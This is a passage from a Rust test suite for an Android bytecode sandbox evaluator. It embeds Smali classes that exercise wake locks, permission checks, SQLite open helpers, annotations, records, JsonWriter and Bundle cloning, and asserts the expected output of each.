    invoke-virtual {v2, v4, v5}, Landroid/os/PowerManager$WakeLock;->acquire(J)V
    invoke-static {v0, v2}, Ltest/PhoneState;->add(Ljava/lang/StringBuilder;Landroid/os/PowerManager$WakeLock;)V
    invoke-static {v4, v5}, Landroid/os/SystemClock;->sleep(J)V
    invoke-static {v0, v2}, Ltest/PhoneState;->add(Ljava/lang/StringBuilder;Landroid/os/PowerManager$WakeLock;)V
    invoke-virtual {v2}, Landroid/os/PowerManager$WakeLock;->release()V
    :try_start
    invoke-virtual {v2}, Landroid/os/PowerManager$WakeLock;->release()V
    :try_end
    .catch Ljava/lang/RuntimeException; {:try_start .. :try_end} :caught
    goto :rest
    :caught
    move-exception v1
    invoke-virtual {v1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :rest
    const-string v1, "notification"
    invoke-virtual {p0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/app/NotificationManager;
    invoke-virtual {v1, v3}, Landroid/app/NotificationManager;->setNotificationDelegate(Ljava/lang/String;)V
    invoke-virtual {v1}, Landroid/app/NotificationManager;->getNotificationDelegate()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const/4 v2, 0x0
    invoke-virtual {v1, v2}, Landroid/app/NotificationManager;->setNotificationDelegate(Ljava/lang/String;)V
    invoke-virtual {v1}, Landroid/app/NotificationManager;->getNotificationDelegate()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    new-instance v1, Landroid/app/ActivityManager$RunningAppProcessInfo;
    invoke-direct {v1}, Landroid/app/ActivityManager$RunningAppProcessInfo;-><init>()V
    invoke-static {v1}, Landroid/app/ActivityManager;->getMyMemoryState(Landroid/app/ActivityManager$RunningAppProcessInfo;)V
    iget v1, v1, Landroid/app/ActivityManager$RunningAppProcessInfo;->importance:I
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    # Rounds down before 1970.
    const-wide/16 v4, -0x1
    new-instance v1, Ljava/util/Date;
    invoke-direct {v1, v4, v5}, Ljava/util/Date;-><init>(J)V
    invoke-virtual {v1}, Ljava/util/Date;->toInstant()Ljava/time/Instant;
    move-result-object v1
    invoke-virtual {v1}, Ljava/time/Instant;->getEpochSecond()J
    move-result-wide v4
    invoke-virtual {v0, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Ljava/time/Instant;->getNano()I
    move-result v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn wake_locks_the_notification_delegate_and_the_memory_state() {
    with_smali(&[("PhoneState.smali", PHONE_STATE_SMALI)], |p| {
        let lift = lift_fn(p);
        let desc = "(Landroid/content/Context;)Ljava/lang/String;";
        let run = find_method(p, "Ltest/PhoneState;", "run", desc);
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let context = WireValue::Unknown {
            ty: "Landroid/content/Context;".into(),
            receiver: false,
        };
        let rep = sess.call(&base_req(run, vec![context]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "01010WakeLock under-locked ttnull100-1999000000"
        );
    })
    .expect("smali test ran");
}

const CHARSET_CLASS_SMALI: &str = r#".class public Ltest/CharsetClass;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 3
    const-string v0, "UTF-8"
    invoke-static {v0}, Ljava/nio/charset/Charset;->forName(Ljava/lang/String;)Ljava/nio/charset/Charset;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn a_charset_has_the_class_of_the_device() {
    assert_eq!(
        run_text("Ltest/CharsetClass;", CHARSET_CLASS_SMALI),
        "com.android.icu.charset.CharsetICU"
    );
}

const PERMISSIONS_SMALI: &str = r#".class public Ltest/Permissions;
.super Ljava/lang/Object;

.method public static run(Landroid/content/Context;)Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "android.permission.WAKE_LOCK"
    invoke-virtual {p0, v1}, Landroid/content/Context;->checkCallingOrSelfPermission(Ljava/lang/String;)I
    move-result v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v1, "com.acme.OWN"
    invoke-virtual {p0, v1}, Landroid/content/Context;->checkSelfPermission(Ljava/lang/String;)I
    move-result v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    # The user has not given it.
    const-string v1, "android.permission.CAMERA"
    invoke-virtual {p0, v1}, Landroid/content/Context;->checkSelfPermission(Ljava/lang/String;)I
    move-result v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    # Not in the manifest.
    const-string v1, "android.permission.VIBRATE"
    invoke-virtual {p0, v1}, Landroid/content/Context;->checkSelfPermission(Ljava/lang/String;)I
    move-result v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    # Of the app by its name, and of one that is not installed.
    invoke-virtual {p0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;
    move-result-object v2
    invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v3
    const-string v1, "android.permission.WAKE_LOCK"
    invoke-virtual {v2, v1, v3}, Landroid/content/pm/PackageManager;->checkPermission(Ljava/lang/String;Ljava/lang/String;)I
    move-result v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v3, "com.google.android.gms"
    invoke-virtual {v2, v1, v3}, Landroid/content/pm/PackageManager;->checkPermission(Ljava/lang/String;Ljava/lang/String;)I
    move-result v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn an_app_has_the_install_time_permissions_of_its_manifest() {
    with_smali(&[("Permissions.smali", PERMISSIONS_SMALI)], |p| {
        let lift = lift_fn(p);
        let desc = "(Landroid/content/Context;)Ljava/lang/String;";
        let run = find_method(p, "Ltest/Permissions;", "run", desc);
        let context = WireValue::Unknown {
            ty: "Landroid/content/Context;".into(),
            receiver: false,
        };
        let req = base_req(run, vec![context]);
        let resp = eval_sandbox(p, &lift, None, Some(&DiscoveryApk), &req);
        assert_eq!(resp.status, EvalStatus::Returned, "{resp:?}");
        assert_eq!(wire_text(resp.value.as_ref().unwrap()), "00-1-10-1");
    })
    .expect("smali test ran");
}

const DB_HELPER_SMALI: &str = r#".class public Ltest/DbHelper;
.super Landroid/database/sqlite/SQLiteOpenHelper;

.field public log:Ljava/lang/StringBuilder;
.field public fail:Z

.method public constructor <init>(Landroid/content/Context;ILjava/lang/StringBuilder;)V
    .registers 6
    const-string v0, "a.db"
    const/4 v1, 0x0
    invoke-direct {p0, p1, v0, v1, p2}, Landroid/database/sqlite/SQLiteOpenHelper;-><init>(Landroid/content/Context;Ljava/lang/String;Landroid/database/sqlite/SQLiteDatabase$CursorFactory;I)V
    iput-object p3, p0, Ltest/DbHelper;->log:Ljava/lang/StringBuilder;
    return-void
.end method

.method private add(Ljava/lang/String;Landroid/database/sqlite/SQLiteDatabase;)V
    .registers 5
    iget-object v0, p0, Ltest/DbHelper;->log:Ljava/lang/StringBuilder;
    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {p2}, Landroid/database/sqlite/SQLiteDatabase;->getVersion()I
    move-result v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    return-void
.end method

.method public onConfigure(Landroid/database/sqlite/SQLiteDatabase;)V
    .registers 4
    const-string v0, "PRAGMA busy_timeout=0;"
    const/4 v1, 0x0
    invoke-virtual {p1, v0, v1}, Landroid/database/sqlite/SQLiteDatabase;->rawQuery(Ljava/lang/String;[Ljava/lang/String;)Landroid/database/Cursor;
    move-result-object v0
    invoke-interface {v0}, Landroid/database/Cursor;->close()V
    const-string v0, "f"
    invoke-direct {p0, v0, p1}, Ltest/DbHelper;->add(Ljava/lang/String;Landroid/database/sqlite/SQLiteDatabase;)V
    return-void
.end method

.method public onCreate(Landroid/database/sqlite/SQLiteDatabase;)V
    .registers 4
    const-string v0, "CREATE TABLE t (a INTEGER)"
    invoke-virtual {p1, v0}, Landroid/database/sqlite/SQLiteDatabase;->execSQL(Ljava/lang/String;)V
    const-string v0, "c"
    invoke-direct {p0, v0, p1}, Ltest/DbHelper;->add(Ljava/lang/String;Landroid/database/sqlite/SQLiteDatabase;)V
    iget-boolean v0, p0, Ltest/DbHelper;->fail:Z
    if-eqz v0, :ok
    new-instance v0, Ljava/lang/RuntimeException;
    const-string v1, "!"
    invoke-direct {v0, v1}, Ljava/lang/RuntimeException;-><init>(Ljava/lang/String;)V
    throw v0
    :ok
    return-void
.end method

.method public onUpgrade(Landroid/database/sqlite/SQLiteDatabase;II)V
    .registers 5
    const-string v0, "u"
    invoke-direct {p0, v0, p1}, Ltest/DbHelper;->add(Ljava/lang/String;Landroid/database/sqlite/SQLiteDatabase;)V
    return-void
.end method

.method public onOpen(Landroid/database/sqlite/SQLiteDatabase;)V
    .registers 3
    const-string v0, "o"
    invoke-direct {p0, v0, p1}, Ltest/DbHelper;->add(Ljava/lang/String;Landroid/database/sqlite/SQLiteDatabase;)V
    return-void
.end method
"#;

const DB_SMALI: &str = r#".class public Ltest/Db;
.super Ljava/lang/Object;

.method private static open(Ltest/DbHelper;)V
    .registers 4
    iget-object v0, p0, Ltest/DbHelper;->log:Ljava/lang/StringBuilder;
    :try_start
    invoke-virtual {p0}, Ltest/DbHelper;->getWritableDatabase()Landroid/database/sqlite/SQLiteDatabase;
    :try_end
    .catch Ljava/lang/RuntimeException; {:try_start .. :try_end} :caught
    const-string v1, ","
    goto :add
    :caught
    move-exception v1
    invoke-virtual {v1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v1
    :add
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run(Landroid/content/Context;)Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v1, Ltest/DbHelper;
    const/4 v2, 0x2
    invoke-direct {v1, p0, v2, v0}, Ltest/DbHelper;-><init>(Landroid/content/Context;ILjava/lang/StringBuilder;)V
    # onCreate throws, so the next attempt starts again.
    const/4 v3, 0x1
    iput-boolean v3, v1, Ltest/DbHelper;->fail:Z
    invoke-static {v1}, Ltest/Db;->open(Ltest/DbHelper;)V
    const/4 v3, 0x0
    iput-boolean v3, v1, Ltest/DbHelper;->fail:Z
    invoke-static {v1}, Ltest/Db;->open(Ltest/DbHelper;)V
    # Open already.
    invoke-static {v1}, Ltest/Db;->open(Ltest/DbHelper;)V
    invoke-virtual {v1}, Ltest/DbHelper;->close()V
    # The file keeps its version.
    invoke-static {v1}, Ltest/Db;->open(Ltest/DbHelper;)V
    new-instance v1, Ltest/DbHelper;
    const/4 v2, 0x3
    invoke-direct {v1, p0, v2, v0}, Ltest/DbHelper;-><init>(Landroid/content/Context;ILjava/lang/StringBuilder;)V
    invoke-static {v1}, Ltest/Db;->open(Ltest/DbHelper;)V
    new-instance v1, Ltest/DbHelper;
    const/4 v2, 0x1
    invoke-direct {v1, p0, v2, v0}, Ltest/DbHelper;-><init>(Landroid/content/Context;ILjava/lang/StringBuilder;)V
    invoke-static {v1}, Ltest/Db;->open(Ltest/DbHelper;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn an_open_helper_creates_and_upgrades_its_database() {
    let sources = [("DbHelper.smali", DB_HELPER_SMALI), ("Db.smali", DB_SMALI)];
    with_smali(&sources, |p| {
        let lift = lift_fn(p);
        let desc = "(Landroid/content/Context;)Ljava/lang/String;";
        let run = find_method(p, "Ltest/Db;", "run", desc);
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let context = WireValue::Unknown {
            ty: "Landroid/content/Context;".into(),
            receiver: false,
        };
        let rep = sess.call(&base_req(run, vec![context]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "f0c0!f0c0o2,,f2o2,f2u2o3,f3Can't downgrade database from version 3 to 1"
        );
    })
    .expect("smali test ran");
}

const MARK_SMALI: &str = r".class public interface abstract annotation Ltest/Mark;
.super Ljava/lang/Object;
.implements Ljava/lang/annotation/Annotation;

.annotation runtime Ljava/lang/annotation/Inherited;
.end annotation
";

const PLAIN_SMALI: &str = r".class public interface abstract annotation Ltest/Plain;
.super Ljava/lang/Object;
.implements Ljava/lang/annotation/Annotation;
";

const ANNOTATED_SMALI: &str = r".class public Ltest/Annotated;
.super Ljava/lang/Object;

.annotation runtime Ltest/Mark;
.end annotation

.annotation runtime Ltest/Plain;
.end annotation

.annotation build Ltest/Annotations;
.end annotation
";

const ANNOTATIONS_SMALI: &str = r#".class public Ltest/Annotations;
.super Ltest/Annotated;

.method private static ask(Ljava/lang/StringBuilder;Ljava/lang/Class;Ljava/lang/Class;)V
    .registers 4
    invoke-virtual {p1, p2}, Ljava/lang/Class;->isAnnotationPresent(Ljava/lang/Class;)Z
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    return-void
.end method

.method private static none(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    .registers 3
    if-nez p1, :some
    const-string v0, "-"
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :some
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 7
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-class v1, Ltest/Annotated;
    const-class v2, Ltest/Annotations;
    const-class v3, Ltest/Mark;
    const-class v4, Ltest/Plain;
    invoke-static {v0, v1, v3}, Ltest/Annotations;->ask(Ljava/lang/StringBuilder;Ljava/lang/Class;Ljava/lang/Class;)V
    invoke-static {v0, v1, v4}, Ltest/Annotations;->ask(Ljava/lang/StringBuilder;Ljava/lang/Class;Ljava/lang/Class;)V
    # Not kept for reflection.
    invoke-static {v0, v1, v2}, Ltest/Annotations;->ask(Ljava/lang/StringBuilder;Ljava/lang/Class;Ljava/lang/Class;)V
    # The subclass inherits one of them.
    invoke-static {v0, v2, v3}, Ltest/Annotations;->ask(Ljava/lang/StringBuilder;Ljava/lang/Class;Ljava/lang/Class;)V
    invoke-static {v0, v2, v4}, Ltest/Annotations;->ask(Ljava/lang/StringBuilder;Ljava/lang/Class;Ljava/lang/Class;)V
    invoke-virtual {v2, v4}, Ljava/lang/Class;->getAnnotation(Ljava/lang/Class;)Ljava/lang/annotation/Annotation;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/Annotations;->none(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v2, v3}, Ljava/lang/Class;->getDeclaredAnnotation(Ljava/lang/Class;)Ljava/lang/annotation/Annotation;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/Annotations;->none(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    const-class v5, Ljava/lang/String;
    invoke-virtual {v5, v3}, Ljava/lang/Class;->getAnnotation(Ljava/lang/Class;)Ljava/lang/annotation/Annotation;
    move-result-object v5
    invoke-static {v0, v5}, Ltest/Annotations;->none(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v2}, Ljava/lang/Class;->getDeclaredAnnotations()[Ljava/lang/annotation/Annotation;
    move-result-object v5
    array-length v5, v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn a_class_tells_its_runtime_annotations() {
    let sources = [
        ("Mark.smali", MARK_SMALI),
        ("Plain.smali", PLAIN_SMALI),
        ("Annotated.smali", ANNOTATED_SMALI),
        ("Annotations.smali", ANNOTATIONS_SMALI),
    ];
    assert_eq!(run_texts("Ltest/Annotations;", &sources), "11010---0");
}

const MODE_SMALI: &str = r#".class public final enum Ltest/Mode;
.super Ljava/lang/Enum;

.field public static final enum ON:Ltest/Mode;

.method static constructor <clinit>()V
    .registers 3
    new-instance v0, Ltest/Mode;
    const-string v1, "ON"
    const/4 v2, 0x0
    invoke-direct {v0, v1, v2}, Ltest/Mode;-><init>(Ljava/lang/String;I)V
    sput-object v0, Ltest/Mode;->ON:Ltest/Mode;
    return-void
.end method

.method private constructor <init>(Ljava/lang/String;I)V
    .registers 3
    invoke-direct {p0, p1, p2}, Ljava/lang/Enum;-><init>(Ljava/lang/String;I)V
    return-void
.end method
"#;

const NAMED_SMALI: &str = r".class public interface abstract annotation Ltest/Named;
.super Ljava/lang/Object;
.implements Ljava/lang/annotation/Annotation;

.annotation system Ldalvik/annotation/AnnotationDefault;
    value = .subannotation Ltest/Named;
        alternate = {}
        count = 7
    .end subannotation
.end annotation

.method public abstract alternate()[Ljava/lang/String;
.end method

.method public abstract count()I
.end method

.method public abstract mode()Ltest/Mode;
.end method

.method public abstract type()Ljava/lang/Class;
.end method

.method public abstract value()Ljava/lang/String;
.end method
";

const NAMES_SMALI: &str = r#".class public Ltest/Names;
.super Ljava/lang/Object;

.field public plain:I

.field public named:I
    .annotation runtime Ltest/Named;
        mode = .enum Ltest/Mode;->ON:Ltest/Mode;
        type = I
        value = "field"
    .end annotation
.end field

.method public static marked()V
    .registers 0
    .annotation runtime Ltest/Named;
        alternate = {
            "a",
            "b"
        }
        mode = .enum Ltest/Mode;->ON:Ltest/Mode;
        type = Ljava/lang/String;
        value = "method"
    .end annotation
    return-void
.end method

.method private static add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    .registers 3
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v0, " "
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method private static add(Ljava/lang/StringBuilder;I)V
    .registers 3
    invoke-static {p1}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v0
    invoke-static {p0, v0}, Ltest/Names;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 9
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-class v1, Ltest/Names;
    const-class v2, Ltest/Named;
    const-class v3, Ltest/Mark;
    const/4 v4, 0x0
    const-string v5, "marked"
    invoke-virtual {v1, v5, v4}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v5
    invoke-virtual {v5, v3}, Ljava/lang/reflect/Method;->getAnnotation(Ljava/lang/Class;)Ljava/lang/annotation/Annotation;
    move-result-object v6
    invoke-static {v0, v6}, Ltest/Names;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-virtual {v5, v2}, Ljava/lang/reflect/Method;->getAnnotation(Ljava/lang/Class;)Ljava/lang/annotation/Annotation;
    move-result-object v6
    check-cast v6, Ltest/Named;
    invoke-interface {v6}, Ltest/Named;->value()Ljava/lang/String;
    move-result-object v7
    invoke-static {v0, v7}, Ltest/Names;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-interface {v6}, Ltest/Named;->count()I
    move-result v7
    invoke-static {v0, v7}, Ltest/Names;->add(Ljava/lang/StringBuilder;I)V
    invoke-interface {v6}, Ltest/Named;->mode()Ltest/Mode;
    move-result-object v7
    sget-object v8, Ltest/Mode;->ON:Ltest/Mode;
    if-ne v7, v8, :other
    invoke-static {v0, v7}, Ltest/Names;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    :other
    invoke-interface {v6}, Ltest/Named;->type()Ljava/lang/Class;
    move-result-object v7
    invoke-static {v0, v7}, Ltest/Names;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-interface {v6}, Ljava/lang/annotation/Annotation;->annotationType()Ljava/lang/Class;
    move-result-object v7
    invoke-static {v0, v7}, Ltest/Names;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-static {v0, v6}, Ltest/Names;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    # Another object of the same annotation is equal to it.
    invoke-virtual {v5}, Ljava/lang/reflect/Method;->getAnnotations()[Ljava/lang/annotation/Annotation;
    move-result-object v5
    aget-object v5, v5, v4
    invoke-virtual {v5, v6}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v5
    invoke-static {v0, v5}, Ltest/Names;->add(Ljava/lang/StringBuilder;I)V
    # That of the field is not, and leaves `alternate` out.
    const-string v5, "named"
    invoke-virtual {v1, v5}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v5
    invoke-virtual {v5, v2}, Ljava/lang/reflect/Field;->getAnnotation(Ljava/lang/Class;)Ljava/lang/annotation/Annotation;
    move-result-object v5
    invoke-virtual {v5, v6}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v7
    invoke-static {v0, v7}, Ltest/Names;->add(Ljava/lang/StringBuilder;I)V
    invoke-static {v0, v5}, Ltest/Names;->add(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    const-string v5, "plain"
    invoke-virtual {v1, v5}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v5
    invoke-virtual {v5, v2}, Ljava/lang/reflect/Field;->isAnnotationPresent(Ljava/lang/Class;)Z
    move-result v5
    invoke-static {v0, v5}, Ltest/Names;->add(Ljava/lang/StringBuilder;I)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn an_annotation_object_gives_its_elements() {
    let sources = [
        ("Mark.smali", MARK_SMALI),
        ("Mode.smali", MODE_SMALI),
        ("Named.smali", NAMED_SMALI),
        ("Names.smali", NAMES_SMALI),
    ];
    assert_eq!(
        run_texts("Ltest/Names;", &sources),
        "null method 7 ON class java.lang.String interface test.Named \
         @test.Named(alternate=[a, b], count=7, mode=ON, type=class java.lang.String, value=method) \
         1 0 @test.Named(alternate=[], count=7, mode=ON, type=int, value=field) 0 "
    );
}

const RECORD_SMALI: &str = r#".class public final Ltest/Point;
.super Ljava/lang/Record;

.annotation system Ldalvik/annotation/Record;
    componentNames = {
        "x"
    }
    componentTypes = {
        I
    }
.end annotation
"#;

const IS_RECORD_SMALI: &str = r".class public final Ltest/IsRecord;
.super Ljava/lang/Object;

.method private static ask(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    .registers 3
    invoke-virtual {p1}, Ljava/lang/Class;->isRecord()Z
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 2
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-class v1, Ltest/Point;
    invoke-static {v0, v1}, Ltest/IsRecord;->ask(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    const-class v1, Ltest/IsRecord;
    invoke-static {v0, v1}, Ltest/IsRecord;->ask(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    const-class v1, Ljava/lang/String;
    invoke-static {v0, v1}, Ltest/IsRecord;->ask(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
";

#[test]
fn a_record_class_says_so() {
    let sources = [
        ("Point.smali", RECORD_SMALI),
        ("IsRecord.smali", IS_RECORD_SMALI),
    ];
    assert_eq!(run_texts("Ltest/IsRecord;", &sources), "100");
}

const JSON_WRITER_SMALI: &str = r#".class public Ltest/Json;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 7
    const-string v6, ""
    new-instance v0, Ljava/io/StringWriter;
    invoke-direct {v0}, Ljava/io/StringWriter;-><init>()V
    new-instance v1, Landroid/util/JsonWriter;
    invoke-direct {v1, v0}, Landroid/util/JsonWriter;-><init>(Ljava/io/Writer;)V
    invoke-virtual {v1}, Landroid/util/JsonWriter;->beginObject()Landroid/util/JsonWriter;
    const-string v2, "a\"b"
    invoke-virtual {v1, v2}, Landroid/util/JsonWriter;->name(Ljava/lang/String;)Landroid/util/JsonWriter;
    move-result-object v3
    const-string v2, "x\n\u2028"
    invoke-virtual {v3, v2}, Landroid/util/JsonWriter;->value(Ljava/lang/String;)Landroid/util/JsonWriter;
    const-string v2, "list"
    invoke-virtual {v1, v2}, Landroid/util/JsonWriter;->name(Ljava/lang/String;)Landroid/util/JsonWriter;
    invoke-virtual {v1}, Landroid/util/JsonWriter;->beginArray()Landroid/util/JsonWriter;
    const-wide/16 v4, -0x5
    invoke-virtual {v1, v4, v5}, Landroid/util/JsonWriter;->value(J)Landroid/util/JsonWriter;
    const/4 v2, 0x7
    invoke-static {v2}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v2
    invoke-virtual {v1, v2}, Landroid/util/JsonWriter;->value(Ljava/lang/Number;)Landroid/util/JsonWriter;
    const/4 v2, 0x1
    invoke-virtual {v1, v2}, Landroid/util/JsonWriter;->value(Z)Landroid/util/JsonWriter;
    invoke-virtual {v1}, Landroid/util/JsonWriter;->nullValue()Landroid/util/JsonWriter;
    :try_start
    invoke-virtual {v1}, Landroid/util/JsonWriter;->endObject()Landroid/util/JsonWriter;
    :try_end
    .catch Ljava/lang/IllegalStateException; {:try_start .. :try_end} :bad
    :back
    invoke-virtual {v1}, Landroid/util/JsonWriter;->endArray()Landroid/util/JsonWriter;
    invoke-virtual {v1}, Landroid/util/JsonWriter;->endObject()Landroid/util/JsonWriter;
    invoke-virtual {v1}, Landroid/util/JsonWriter;->close()V
    invoke-virtual {v0}, Ljava/io/StringWriter;->toString()Ljava/lang/String;
    move-result-object v0
    invoke-virtual {v0, v6}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
    :bad
    move-exception v6
    invoke-virtual {v6}, Ljava/lang/IllegalStateException;->getMessage()Ljava/lang/String;
    move-result-object v6
    goto :back
.end method
"#;

#[test]
fn a_json_writer_writes_compact_json() {
    assert_eq!(
        run_text("Ltest/Json;", JSON_WRITER_SMALI),
        r#"{"a\"b":"x\n\u2028","list":[-5,7,true,null]}"#.to_owned()
            + "Nesting problem: [NONEMPTY_DOCUMENT, NONEMPTY_OBJECT, NONEMPTY_ARRAY]"
    );
}

const BUNDLE_CLONE_SMALI: &str = r#".class public Ltest/BundleClone;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v1, Landroid/os/Bundle;
    invoke-direct {v1}, Landroid/os/Bundle;-><init>()V
    new-instance v2, Landroid/os/Bundle;
    invoke-direct {v2}, Landroid/os/Bundle;-><init>()V
    const-string v3, "k"
    invoke-virtual {v1, v3, v2}, Landroid/os/Bundle;->putBundle(Ljava/lang/String;Landroid/os/Bundle;)V
    invoke-virtual {v1}, Landroid/os/Bundle;->clone()Ljava/lang/Object;
    move-result-object v4
    check-cast v4, Landroid/os/Bundle;
    invoke-virtual {v1}, Landroid/os/Bundle;->clear()V
    invoke-virtual {v1}, Landroid/os/Bundle;->size()I
    move-result v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Landroid/os/Bundle;->size()I
    move-result v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    # The values are not copied.
    invoke-virtual {v4, v3}, Landroid/os/Bundle;->getBundle(Ljava/lang/String;)Landroid/os/Bundle;
    move-result-object v1
    if-ne v1, v2, :copied
    const-string v1, "same"
